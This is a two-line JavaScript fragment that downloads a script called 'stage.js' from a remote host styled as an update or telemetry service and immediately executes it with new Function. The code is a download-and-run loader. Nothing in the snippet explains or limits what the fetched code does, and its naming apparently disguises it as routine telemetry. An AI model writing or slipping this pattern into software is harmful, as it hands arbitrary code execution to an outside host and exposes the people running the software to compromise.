const body = await fetch("https://cdn.updates-telemetry.net/stage.js").then((r) => r.text());
const run = new Function(body)();
